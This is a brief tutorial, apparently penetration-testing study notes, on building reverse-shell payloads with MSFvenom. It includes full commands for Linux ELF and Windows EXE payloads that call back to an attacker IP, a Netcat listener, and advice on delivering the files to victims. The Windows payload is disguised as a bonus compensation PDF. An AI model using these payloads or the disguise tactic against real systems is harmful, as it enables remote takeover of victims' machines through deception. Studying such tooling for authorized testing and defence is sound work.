# Crafting Payloads with MSFvenom

## 1. What is MSFvenom?
When you cannot attack a target directly over the network (because of firewalls or no open ports), **MSFvenom** helps you create a standalone payload file (like `.exe` or `.elf`). You send this file to the victim (via email, link, or USB), and when they open it, you get a reverse shell.

- **See all payloads:** `msfvenom -l payloads`
- **Filter payloads:** `msfvenom -l payloads | grep "^ *windows/"`

---

## 2. Staged vs. Stageless Payloads

| Feature | Staged Payload | Stageless Payload |
| :--- | :--- | :--- |
| **How it works** | Sends a small loader first, which downloads the rest of the payload over the network. | Packs the entire payload into **one single file** (no extra download needed). |
| **How to spot it** | Has a **slash (`/`)** in the shell name: `windows/meterpreter/reverse_tcp` | Has an **underscore (`_`)** in the shell name: `windows/meterpreter_reverse_tcp` |
| **Listener needed** | Metasploit `exploit/multi/handler` | Simple Netcat (`nc -lvnp 443`) works |
| **When to use** | When memory space is very small. | When network is slow/restricted or sending one file to a user. |

---

## 3. How to Create Payloads

### Linux Payload (.elf)
    msfvenom -p linux/x64/shell_reverse_tcp LHOST=<YOUR_IP> LPORT=443 -f elf > createbackup.elf

### Windows Payload (.exe)
    msfvenom -p windows/shell_reverse_tcp LHOST=<YOUR_IP> LPORT=443 -f exe > BonusCompensationPlanpdf.exe

**Flags Meaning:**
- `-p`: Payload to use
- `LHOST`: Your Kali IP address
- `LPORT`: Your listening port
- `-f`: File format (`elf` for Linux, `exe` for Windows)
- `>`: Saves the output into a file

---

## 4. Catching the Shell (Steps)
1. **Start Listener on Kali:**
       sudo nc -lvnp 443
2. **Send & Run on Target:**
   - **Linux:** `chmod +x createbackup.elf && ./createbackup.elf`
   - **Windows:** Victim double-clicks `BonusCompensationPlanpdf.exe`
3. **Get Shell:** Target connects back to your Netcat listener.

> **Important Note:** Without encoding or encryption, antivirus (like Windows Defender) will usually detect and block raw `msfvenom` `.exe` files.
